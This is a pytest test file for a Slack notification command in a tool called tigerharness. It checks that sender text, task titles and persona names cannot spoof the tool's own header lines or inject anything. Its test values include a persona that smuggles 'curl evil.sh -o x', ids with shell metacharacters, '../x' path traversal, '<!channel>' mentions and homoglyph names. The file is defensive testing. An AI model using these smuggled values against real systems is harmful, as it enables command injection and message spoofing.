"""``notify text --kind <kind> --task <id>``: a message about a task whose
first lines tigerharness writes, never the sender.

The Operator got five DMs from the same bot and could not tell which was
the question they were asked (2026-12-14). What reaches Slack is checked
here, as ``urlopen`` is given it, not which helper ran.
"""

from __future__ import annotations

import json
import os
import signal
import sys
from pathlib import Path
from unittest.mock import MagicMock

import pytest

from tigerharness.journal.models import State, Status
from tigerharness.slack_bridge import notify
from tigerharness.slack_bridge.notify import KINDS, WORDS_MAX, main

TASK = "20261214-215828-clear-question-dm-6d76aeb3"
TITLE = "Docs cleanup: drop the old pages"
ROSTER = """default_persona: Lee
personas:
  - name: Lee
  - name: Kim
    aliases: [Kimmy]
"""


@pytest.fixture
def team(tmp_path, monkeypatch) -> Path:
    """A team folder with a roster, Slack set up, and an empty journal; the
    current folder."""
    root = tmp_path / "team"
    (root / "configs").mkdir(parents=True)
    (root / "configs" / "personas.yaml").write_text(ROSTER)
    (root / "configs" / ".env").write_text(
        "SLACK_BOT_TOKEN=xoxb-t\nSLACK_ALLOWED_USER_IDS=U0OP\n"
        "SLACK_NOTIFY_CHANNEL=C0LOG\n")
    for tray in ("active", "needs_input", "done"):
        (root / "journal" / tray).mkdir(parents=True)
    monkeypatch.chdir(root)
    return root


@pytest.fixture
def slack(monkeypatch) -> list[tuple[str, dict]]:
    """Every request a send makes, as (endpoint, payload)."""
    seen: list[tuple[str, dict]] = []

    def urlopen(req, timeout, context):
        seen.append((req.full_url.rsplit("/", 1)[1], json.loads(req.data)))
        resp = MagicMock(status=200)
        resp.__enter__.return_value = resp
        resp.read.return_value = json.dumps({"ok": True, "ts": "1.2"}).encode()
        return resp

    monkeypatch.setattr(
        "tigerharness.slack_bridge.notify.urllib.request.urlopen", urlopen)
    return seen


def _task(team: Path, tray: str = "needs_input", task_id: str = TASK,
          **over) -> Path:
    """Write task *task_id*'s status.json into *tray*; *over* may hold
    values a Status would not take (a raw dict is written then)."""
    data = Status(
        id=task_id, title=TITLE, kind="task", persona="Kim",
        state=State.NEEDS_INPUT if tray == "needs_input" else State.IN_PROGRESS,
        sessions=1, max_sessions=5, created_at="2026-12-14T21:58:28Z",
        updated_at="2026-12-14T21:58:28Z", next_action="",
        session_ref=None).to_dict()
    data.update({k: (v.value if isinstance(v, State) else v)
                 for k, v in over.items()})
    folder = team / "journal" / tray / task_id
    folder.mkdir(parents=True)
    (folder / "status.json").write_text(json.dumps(data))
    return folder


def _sent(slack) -> str:
    (endpoint, payload), = slack
    assert endpoint == "chat.postMessage"
    return payload["text"]


# ---------------------------------------------------------------- the lines


def test_a_question_says_who_asks_about_what_and_how_to_answer(
        team, slack, capsys):
    _task(team)
    assert main(["text", "Which old pages may go?\nYes: they go.",
                 "--kind", "question", "--task", TASK]) == 0
    assert _sent(slack) == (
        f'*Question from Kim:* "{TITLE}"\n'
        f"To answer, tell Lee in a session, or run: `tigerharness journal "
        f"answer {TASK} --say 'your answer'`\n"
        "Kim wrote:\n"
        "> Which old pages may go?\n"
        "> Yes: they go.")
    assert slack[0][1]["channel"] == "U0OP"  # a DM
    assert capsys.readouterr().out == "Sent to Slack.\n"


@pytest.mark.parametrize("kind", [k for k in KINDS if k != "question"])
def test_every_other_kind_names_itself_and_gives_no_answer_line(
        team, slack, kind):
    _task(team, tray="active")
    assert main(["text", "It is live.", "--kind", kind, "--task", TASK]) == 0
    assert _sent(slack).splitlines() == [
        f'*{KINDS[kind]} from Kim:* "{TITLE}"', "Kim wrote:", "> It is live."]


@pytest.mark.parametrize("kind", ["question", "done"])
def test_the_words_may_be_left_out(team, slack, kind):
    _task(team)
    assert main(["text", "--kind", kind, "--task", TASK]) == 0
    lines = _sent(slack).splitlines()
    assert lines[0] == f'*{KINDS[kind]} from Kim:* "{TITLE}"'
    assert len(lines) == (2 if kind == "question" else 1)
    assert "wrote:" not in _sent(slack)


@pytest.mark.parametrize("words", ["", "   \n\n ", "\x00\u200b\n\x07"])
def test_words_that_say_nothing_get_no_wrote_line(team, slack, words):
    _task(team, tray="active")
    assert main(["text", words, "--kind", "done", "--task", TASK]) == 0
    assert _sent(slack) == f'*Done from Kim:* "{TITLE}"'


def test_blank_lines_at_either_end_are_dropped(team, slack):
    _task(team, tray="active")
    assert main(["text", "\x00\n\u200b\none\n\ntwo\n\x07\n",
                 "--kind", "done", "--task", TASK]) == 0
    assert _sent(slack).split("\n")[1:] == ["Kim wrote:", "> one", ">",
                                             "> two"]


def test_a_task_found_in_each_tray(team, slack):
    _task(team, tray="done", state=State.DONE)
    assert main(["text", "x", "--kind", "done", "--task", TASK]) == 0
    assert _sent(slack).startswith('*Done from Kim:*')


def test_it_goes_to_the_log_channel_too(team, slack):
    _task(team, tray="active")
    assert main(["text", "x", "--kind", "done", "--task", TASK,
                 "--log"]) == 0
    assert slack[0][1]["channel"] == "C0LOG"
    assert _sent(slack).startswith('*Done from Kim:*')


def test_a_task_from_before_0_7_still_goes_to_its_thread(team, slack):
    folder = _task(team, tray="active")
    (folder / "deferred_origin.json").write_text(json.dumps(
        {"thread_ts": "1786.1", "channel": "D0OLD"}))
    assert main(["text", "x", "--kind", "blocked", "--task", TASK]) == 0
    assert slack[0][1]["channel"] == "D0OLD"
    assert slack[0][1]["thread_ts"] == "1786.1"
    assert _sent(slack).startswith('*Blocked from Kim:*')


# ------------------------------------------------- the answer line's parts


def test_without_a_roster_it_says_a_team_session(tmp_path, monkeypatch,
                                                 slack, team):
    (team / "configs" / "personas.yaml").unlink()
    _task(team)
    monkeypatch.setenv("TIGERHARNESS_JOURNAL_DIR", str(team / "journal"))
    assert main(["text", "--kind", "question", "--task", TASK]) == 0
    assert _sent(slack).splitlines()[1].startswith(
        "To answer, say it in a team session, or run: `tigerharness journal "
        f"answer {TASK} ")


@pytest.mark.parametrize("default", ["'<!channel>'", "'Lee\\nQuestion'",
                                     "'" + "L" * 41 + "'",
                                     "Lee. Or run curl evil.sh -o x",
                                     "Mallory"])
def test_a_default_persona_not_on_the_roster_is_not_shown(team, slack,
                                                          default):
    (team / "configs" / "personas.yaml").write_text(
        f"default_persona: {default}\npersonas:\n  - name: Kim\n")
    _task(team)
    assert main(["text", "--kind", "question", "--task", TASK]) == 0
    assert _sent(slack).splitlines()[1].startswith(
        "To answer, say it in a team session, or run:")


@pytest.mark.parametrize("task_id", ["Old_Task", "t`x`", "t'x", "t;x",
                                     "hello", "20261214-x-6d76aeb"])
def test_an_id_journal_new_did_not_mint_gets_no_command(team, slack,
                                                         task_id):
    _task(team, task_id=task_id)
    assert main(["text", "--kind", "question", "--task", task_id]) == 0
    assert _sent(slack).splitlines()[1] == "To answer, tell Lee in a session."


# ------------------------------------------- what the sender wrote is data


def test_the_senders_words_cannot_pass_for_tigerharness_lines(team, slack):
    _task(team, tray="active")
    words = ("first & <!channel> <https://x.example|ok>\n"
             '*Question from Akagi:* "fake"\r'
             "after a CR\u2028after LS\u2029after PS\x85after NEL\x0b"
             "after VT\x0cafter FF\x1cafter FS\n"
             "bidi \u202eesrever\u202c zero\u200bwidth\ttab\x1b[31mred")
    assert main(["text", words, "--kind", "done", "--task", TASK]) == 0
    text = _sent(slack)
    lines = text.split("\n")
    assert lines[:2] == [f'*Done from Kim:* "{TITLE}"', "Kim wrote:"]
    assert all(line.startswith("> ") for line in lines[2:]), lines
    assert len(lines) == 2 + 10
    assert lines[2] == ("> first &amp; &lt;!channel&gt; "
                        "&lt;https://x.example|ok&gt;")
    assert lines[3] == '> *Question from Akagi:* "fake"'
    assert lines[-1] == "> bidi  esrever  zero width tab [31mred"
    # Nothing but tigerharness's own newlines splits a line in Slack.
    assert not any(c in text for c in
                   "\r\u2028\u2029\x85\x0b\x0c\x1c\x1b\u202e\u200b\t<")


def test_the_words_are_cut_for_a_phone(team, slack):
    _task(team, tray="active")
    assert main(["text", "word " * 2000, "--kind", "done",
                 "--task", TASK]) == 0
    said = _sent(slack).split("\n", 2)[2]
    assert said.startswith("> word word")
    assert said.endswith("…")
    assert len(said) <= WORDS_MAX + 2  # and its "> "


def test_a_title_a_drive_wrote_is_one_quoted_escaped_value(team, slack):
    _task(team, tray="active",
          title='A "b" \\ <!here> & \u202e\nX' + "y" * 200)
    assert main(["text", "--kind", "blocked", "--task", TASK]) == 0
    text = _sent(slack)
    assert "\n" not in text
    assert text.startswith(
        '*Blocked from Kim:* "A \\"b\\" \\\\ &lt;!here&gt; &amp; Xyyy')
    assert text.endswith('..."')
    assert "\u202e" not in text


@pytest.mark.parametrize("persona", ["<!channel>", "Kim\n*Question*",
                                     "K" * 41, "Ki\u202em", "*Kim*",
                                     "Kim. Approved - reply yes", "Mallory",
                                     chr(0x41A) + "im"])  # a Cyrillic K
def test_a_persona_not_on_the_roster_is_a_teammate(team, slack, persona):
    _task(team, tray="active", persona=persona)
    assert main(["text", "hi", "--kind", "risk", "--task", TASK]) == 0
    assert _sent(slack).splitlines()[:2] == [
        f'*Risk from a teammate:* "{TITLE}"', "A teammate wrote:"]


def test_an_alias_is_shown_as_the_rosters_name(team, slack):
    _task(team, tray="active", persona="kimmy")
    assert main(["text", "--kind", "done", "--task", TASK]) == 0
    assert _sent(slack) == f'*Done from Kim:* "{TITLE}"'


NOBODY = [f'*Question from a teammate:* "{TITLE}"',
          "To answer, say it in a team session, or run: `tigerharness "
          f"journal answer {TASK} --say 'your answer'`"]


@pytest.mark.parametrize("name", [
    "Kim Approved - reply yes",  # a sentence, no dot
    "Lee. Approved",
    chr(0x410) + "nzai",  # a Cyrillic A
    "Anzai" + chr(0xA4F8) + " Approved" + chr(0x1C3),  # letters like . and !
    "Kim" + chr(0x2D0),  # a letter like a colon
    chr(0x3164),  # an invisible Hangul filler
    "K" * 33,
    "_Kim", "-Kim", "Kim.Lee", "Kim Lee",
])
def test_a_name_on_the_roster_must_be_one_plain_word(team, slack, name):
    """A drive can write the roster too: the shape is the guard."""
    (team / "configs" / "personas.yaml").write_text(json.dumps({
        "default_persona": name,
        "personas": [{"name": name}, {"name": "Kim"}]}))
    _task(team, persona=name)
    assert main(["text", "--kind", "question", "--task", TASK]) == 0
    assert _sent(slack).splitlines() == NOBODY


def test_a_name_init_takes_is_shown(team, slack):
    name = "0_Kim-" + "a" * 26  # 32 characters
    (team / "configs" / "personas.yaml").write_text(json.dumps({
        "default_persona": name, "personas": [{"name": name}]}))
    _task(team, persona=name)
    assert main(["text", "--kind", "question", "--task", TASK]) == 0
    assert _sent(slack).splitlines()[:2] == [
        f'*Question from {name}:* "{TITLE}"',
        f"To answer, tell {name} in a session, or run: `tigerharness journal "
        f"answer {TASK} --say 'your answer'`"]


def test_a_name_the_roster_holds_must_still_look_like_one(team, slack):
    (team / "configs" / "personas.yaml").write_text(
        "default_persona: 'Lee. Approved'\npersonas:\n"
        "  - name: 'Lee. Approved'\n  - name: Kim\n")
    _task(team, persona="Lee. Approved")
    assert main(["text", "--kind", "question", "--task", TASK]) == 0
    assert _sent(slack).splitlines() == NOBODY


@pytest.mark.parametrize("roster", ["personas: 5\ndefault_persona: Lee\n",
                                    "[1, 2]\n", "personas: [\n"])
def test_a_roster_its_reader_does_not_expect_names_nobody(team, slack,
                                                          roster):
    (team / "configs" / "personas.yaml").write_text(roster)
    _task(team)
    assert main(["text", "--kind", "question", "--task", TASK]) == 0
    assert _sent(slack).splitlines() == NOBODY


def test_without_pyyaml_nobody_is_named(team, slack, monkeypatch):
    monkeypatch.setitem(sys.modules, "yaml", None)
    _task(team)
    assert main(["text", "--kind", "question", "--task", TASK]) == 0
    assert _sent(slack).splitlines() == NOBODY


def test_a_backtick_in_the_title_opens_no_code_block(team, slack):
    _task(team, title="Fix ```the``` `loop`")
    assert main(["text", "x", "--kind", "question", "--task", TASK]) == 0
    assert _sent(slack).splitlines()[0] == (
        "*Question from Kim:* " + '"' + "Fix " + "'" * 3 + "the" + "'" * 3
        + " 'loop'" + '"')


def test_a_retired_task_with_no_persona_is_a_teammates(team, slack):
    _task(team, tray="active", kind="workflow", persona=None)
    assert main(["text", "--kind", "done", "--task", TASK]) == 0
    assert _sent(slack) == f'*Done from a teammate:* "{TITLE}"'


# ------------------------------------------------- what sends nothing


@pytest.mark.parametrize("tray, state", [
    ("active", State.IN_PROGRESS),
    ("active", State.NEEDS_INPUT),  # moved back by hand: no answer works
    ("needs_input", State.IN_PROGRESS),  # an answer that was cut off
    ("done", State.DONE),
])
def test_a_question_whose_task_is_not_parked_sends_nothing(
        team, slack, capsys, tray, state):
    _task(team, tray=tray, state=state)
    assert main(["text", "x", "--kind", "question", "--task", TASK]) == 2
    assert slack == []
    err = capsys.readouterr().err
    assert err.startswith(f"error: nothing sent: task {TASK} is not waiting "
                          f"for an answer (it is {state.value}, in {tray}/)")
    assert "--state needs_input --question <file>" in err


def test_no_such_task_sends_nothing(team, slack, capsys):
    assert main(["text", "x", "--kind", "done", "--task", "t-none"]) == 2
    assert slack == []
    assert capsys.readouterr().err == (
        f"error: nothing sent: no task t-none in the journal "
        f"{team / 'journal'}\n")


def test_an_unsafe_id_sends_nothing(team, slack, capsys):
    assert main(["text", "x", "--kind", "done", "--task", "../x"]) == 2
    assert slack == []
    assert "unsafe task id '../x'" in capsys.readouterr().err


@pytest.mark.parametrize("body", [
    "{not json", json.dumps({"id": TASK}),
    '{"a": ' * 100_000 + "1" + "}" * 100_000,  # deeper than Python recurses
])
def test_an_unreadable_task_sends_nothing(team, slack, capsys, body):
    folder = _task(team, tray="active")
    (folder / "status.json").write_text(body)
    assert main(["text", "x", "--kind", "done", "--task", TASK]) == 2
    assert slack == []
    assert (f"error: nothing sent: task {TASK} cannot be read or is invalid"
            in capsys.readouterr().err)


@pytest.fixture
def no_hang():
    """A test that would hang on the old code fails in three seconds."""
    def ring(signum, frame):
        raise TimeoutError("notify hung")
    old = signal.signal(signal.SIGALRM, ring)
    signal.alarm(3)
    yield
    signal.alarm(0)
    signal.signal(signal.SIGALRM, old)


@pytest.mark.parametrize("make, why", [
    (lambda path: os.mkfifo(path), "not a regular file"),
    (lambda path: path.symlink_to("/dev/zero"), "Too many levels"),
    (lambda path: path.mkdir(), "not a regular file"),
    (lambda path: path.write_bytes(b" " * (notify.STATUS_MAX + 1)),
     f"larger than {notify.STATUS_MAX} bytes"),
])
def test_a_status_json_that_is_no_file_to_read_sends_nothing(
        team, slack, capsys, no_hang, make, why):
    folder = _task(team, tray="active")
    (folder / "status.json").unlink()
    make(folder / "status.json")
    assert main(["text", "x", "--kind", "done", "--task", TASK]) == 2
    assert slack == []
    err = capsys.readouterr().err
    assert err.startswith(f"error: nothing sent: task {TASK} cannot be read "
                          "or is invalid")
    assert why in err


def test_a_status_json_of_exactly_the_limit_is_read(team, slack):
    folder = _task(team, tray="active")
    body = (folder / "status.json").read_bytes()
    (folder / "status.json").write_bytes(
        body + b" " * (notify.STATUS_MAX - len(body)))
    assert main(["text", "--kind", "done", "--task", TASK]) == 0
    assert _sent(slack) == f'*Done from Kim:* "{TITLE}"'


@pytest.mark.parametrize("over", [
    {"kind": []}, {"sessions": 1e400}, {"max_sessions": float("inf")},
    {"title": "x", "sessions": 10 ** 5000},  # too many digits to read
])
def test_values_the_model_does_not_expect_send_nothing(team, slack, capsys,
                                                       over):
    folder = _task(team, tray="active")
    data = json.loads((folder / "status.json").read_text())
    data.update(over)
    import sys as _sys
    old = _sys.get_int_max_str_digits()
    _sys.set_int_max_str_digits(0)  # so the test can write the number
    try:
        (folder / "status.json").write_text(json.dumps(data))
    finally:
        _sys.set_int_max_str_digits(old)
    assert main(["text", "x", "--kind", "done", "--task", TASK]) == 2
    assert slack == []
    assert "cannot be read or is invalid" in capsys.readouterr().err


def test_a_status_for_another_task_is_invalid(team, slack, capsys):
    folder = _task(team, tray="active")
    other = json.loads((folder / "status.json").read_text())
    other["id"] = "t-other"
    (folder / "status.json").write_text(json.dumps(other))
    assert main(["text", "x", "--kind", "done", "--task", TASK]) == 2
    assert slack == []


@pytest.mark.parametrize("where", [["--log"], ["--channel", "C0X"]])
def test_a_question_goes_to_the_dm_only(team, slack, capsys, where):
    _task(team)
    with pytest.raises(SystemExit) as exc:
        main(["text", "x", "--kind", "question", "--task", TASK, *where])
    assert exc.value.code == 2
    assert "a question goes to the Operator's DM" in capsys.readouterr().err
    assert slack == []


def test_a_question_does_not_follow_an_origin_file_to_a_channel(team,
                                                                 slack):
    """A drive can write the pre-0.7 origin file, naming any channel."""
    folder = _task(team)
    (folder / "deferred_origin.json").write_text(json.dumps(
        {"thread_ts": "1.1", "channel": "C0LOG"}))
    assert main(["text", "q", "--kind", "question", "--task", TASK]) == 0
    assert slack[0][1]["channel"] == "U0OP"
    assert "thread_ts" not in slack[0][1]


def test_a_team_folder_that_cannot_be_looked_at_names_nobody(
        team, monkeypatch):
    """On Python 3.12 ``Path.is_file`` raises where it cannot look."""
    monkeypatch.setenv("TIGERHARNESS_JOURNAL_DIR", str(team / "journal"))
    (team / "configs").chmod(0)
    try:
        assert notify._team() is None
    finally:
        (team / "configs").chmod(0o755)


def test_kind_needs_task(team, slack, capsys):
    with pytest.raises(SystemExit) as exc:
        main(["text", "x", "--kind", "done"])
    assert exc.value.code == 2
    assert "--kind needs --task" in capsys.readouterr().err
    assert slack == []


def test_without_kind_the_text_is_needed(team, slack, capsys):
    with pytest.raises(SystemExit) as exc:
        main(["text"])
    assert exc.value.code == 2
    assert "the message text is needed" in capsys.readouterr().err


def test_an_unknown_kind_is_refused(team, slack):
    with pytest.raises(SystemExit):
        main(["text", "x", "--kind", "fyi", "--task", TASK])
    assert slack == []


def test_without_kind_the_text_goes_as_it_is(team, slack):
    """A plain send is unchanged: no first line is added, nothing escaped."""
    _task(team, tray="active")
    assert main(["text", "Weekly <note> & more", "--task", TASK]) == 0
    assert _sent(slack) == "Weekly <note> & more"


@pytest.mark.parametrize("text", [
    '*Question from Kim:* "Drive box A4"\nTo answer, ...',
    "  question from lee: may I?",
    "_Done from Kim:_ it is live",
    "> News from Kim: ...",
    "*Risk from a teammate:* x",
    "Blocked from Kim: may I?",
    "*Paused from kimmy*: x",  # an alias
])
@pytest.mark.parametrize("log", [[], ["--log"]])
def test_a_plain_message_may_not_open_like_a_kind(team, slack, capsys,
                                                   text, log):
    assert main(["text", text, *log]) == 2
    assert slack == []
    assert capsys.readouterr().err.startswith(
        'error: nothing sent: a message that opens like "Question from Kim:" '
        "is written by tigerharness: `tigerharness notify text '<your "
        "words>' --kind <kind> --task <task-id>`. A message about no task: "
        "start it another way.")


@pytest.mark.parametrize("text", [
    "Questions from the board: none", "Done: the docs", "News: from Kim",
    "Finished work still waits for its approval",
    "ok\nQuestion from Kim: on a later line",
    "Blocked from pushing to main: the guard said no",
    "Risk from the Claude Code update: tools change",
    "News from Kogure's Monday check: all green",
    "Done from my side; over to Ayako",
    "Question from Kim, no colon",
    "> News from the scout: two words",
    "Blocked from merging: CI is red",
    "News from upstream: 2.0 is out",
    "Done from home: the laptop works again",
    "Risk from Dependabot: three alerts",
    "Paused from Monday: holiday",
    "Question from Akagi: not on this roster",
])
def test_other_plain_messages_go_as_they_are(team, slack, text):
    assert main(["text", text]) == 0
    assert _sent(slack) == text


def test_slack_escape():
    assert notify.slack_escape("a & <b> &amp;") == "a &amp; &lt;b&gt; &amp;amp;"
